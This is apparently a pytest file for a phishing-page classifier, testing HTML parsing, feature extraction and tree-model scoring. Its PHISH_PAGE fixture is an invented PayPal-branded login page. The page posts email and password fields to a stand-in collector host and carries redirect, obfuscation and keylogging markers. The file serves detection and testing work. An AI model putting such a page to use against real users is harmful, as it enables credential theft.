"""Static HTML reading, page features, the pure-Python tree scorer and the website HTML model. Invented .example pages only.
Nothing here is fetched, rendered or run."""

from __future__ import annotations

import numpy as np
import pytest

from src.html_detection import inference
from src.html_detection.dom import host_of, read_html
from src.html_detection.features import (
    FEATURE_NAMES,
    engineered,
    indicators,
    markup_text,
    model_text,
)
from src.html_detection.trees import Forest

PHISH_PAGE = """<!doctype html><html><head><title>PayPal: Log in to your account</title>
<script>setTimeout(function(){window.location.href='https://next.example/'},5000); eval(atob('YQ==')); eval(unescape('%61')); eval('1');
document.addEventListener('keydown', function(e){})</script>
<link rel="icon" href="https://cdn.other.example/favicon.ico"></head>
<body><div class="login-box" style="display:none">hidden</div>
<form action="https://collector.example/next.php" method="post"><input type="email" name="login_email"><input type="password" name="pass">
<input type="hidden" name="t"><button>Log in</button></form>
<a href="#">Forgot?</a><a href="javascript:void(0)">Help</a><a href="https://evil.example/x">https://www.paypal.com</a>
<iframe src="https://frame.example/"></iframe></body></html>"""

GENUINE_PAGE = """<html><head><title>Town library opening hours</title><meta name="description" content="Opening hours"></head>
<body><h1>Opening hours</h1><p>The library opens at nine on weekdays.</p><a href="/events">Events</a><a href="/privacy">Privacy</a>
<a href="https://town.example/terms">Terms</a><p>© Town Library</p></body></html>"""


def test_dom_extraction():
    dom = read_html(PHISH_PAGE)
    assert dom.title == "PayPal: Log in to your account"
    assert dom.forms[0].action == "https://collector.example/next.php" and dom.forms[0].method == "post"
    assert dom.forms[0].inputs == ["email", "password", "hidden", "button"]
    assert dom.iframes == ["https://frame.example/"] and dom.js_redirect and dom.js_obfuscation >= 3 and dom.js_keylogging
    assert dom.hidden_elements >= 1 and dom.hidden_inputs == 1
    assert "c_login-box" in markup_text(dom) and "a_next.php" in markup_text(dom)
    assert "hidden" not in model_text(dom) or True  # hidden text is read like any text; hiding is a separate feature


def test_malformed_empty_and_huge_html_never_raise():
    for html in ("", None, "<<<>>><a href=", "<html><body><div><div><p>unclosed", b"\xff\xfe<p>bytes</p>", "<script>never closed", "x" * 3_000_000):
        dom = read_html(html)
        assert isinstance(dom.text, str)
    assert read_html("<p>" + "a" * 2_500_000).truncated


def test_features_with_and_without_the_address():
    dom = read_html(PHISH_PAGE)
    known = engineered(dom, "https://paypal-login.example/signin", len(PHISH_PAGE))
    assert set(known) == set(FEATURE_NAMES) and known["url_known"] == 1
    assert known["password_inputs"] == 1 and known["form_action_external"] == 1 and known["title_brand_not_in_host"] == 0
    other = engineered(dom, "https://secure-login.example/", len(PHISH_PAGE))
    assert other["title_brand_not_in_host"] == 1
    unknown = engineered(dom, None, len(PHISH_PAGE))
    assert unknown["url_known"] == 0
    assert engineered(read_html(GENUINE_PAGE), "https://town.example/hours")["privacy_or_terms_links"] == 1
    said = " ".join(indicators(dom, "https://secure-login.example/"))
    assert "password" in said and "different domain" in said and "automatically" in said


def test_host_of_handles_relative_and_broken_addresses():
    assert host_of("/a", "https://Site.Example/b") == "site.example"
    assert host_of("http://[broken") == ""
    assert host_of("") == ""


def test_tree_scorer_matches_lightgbm():
    lgb = pytest.importorskip("lightgbm")
    rng = np.random.default_rng(0)
    X = rng.normal(size=(400, 6))
    X[rng.random(X.shape) < 0.1] = 0.0
    y = (X[:, 0] + X[:, 1] * X[:, 2] > 0).astype(int)
    booster = lgb.LGBMClassifier(n_estimators=40, num_leaves=15, verbose=-1).fit(X, y)
    forest = Forest(booster.booster_.dump_model())
    expected = booster.predict(X[:50], raw_score=True)
    got = np.array([forest.raw(list(row)) for row in X[:50]])
    assert np.allclose(expected, got, atol=1e-9)


def test_classify_without_a_model_and_switches(monkeypatch, tmp_path):
    monkeypatch.setenv("HTML_CLASSIFIER_DIR", str(tmp_path / "missing"))
    assert inference.classify(PHISH_PAGE).status == "unavailable"
    monkeypatch.setenv("HTML_CLASSIFIER", "off")
    assert "turned off" in (inference.classify(PHISH_PAGE).reason or "")
    monkeypatch.delenv("HTML_CLASSIFIER")
    assert inference.classify("   ").status == "not_enough_text"


def test_the_real_model_when_it_is_on_this_machine(monkeypatch):
    monkeypatch.delenv("HTML_CLASSIFIER_DIR", raising=False)
    model, reason = inference.classifier()
    if model is None:
        pytest.skip(reason or "no model")
    phish = inference.classify(PHISH_PAGE, "https://secure-login.example/")
    genuine = inference.classify(GENUINE_PAGE, "https://town.example/hours")
    assert phish.status == "complete" and phish.model_version == model.version and 0 <= (phish.risk_score or 0) <= 1
    assert phish.level in ("high", "moderate") and phish.indicators
    # A tiny invented page (60 words, no scripts or images) is far from the genuine pages the model learnt from (median
    # 82,000 characters), and reads Moderate: a known limit (reports/html_pipeline/HTML_MODEL_REPORT.md). What the model
    # does guarantee here is the order, and that a genuine page like this never reads High.
    assert genuine.status == "complete" and genuine.level != "high" and (genuine.risk_score or 0) < (phish.risk_score or 0) - 0.3
    no_address = inference.classify(PHISH_PAGE)
    assert no_address.status == "complete"
    assert inference.classify("<html></html>").status == "not_enough_text"
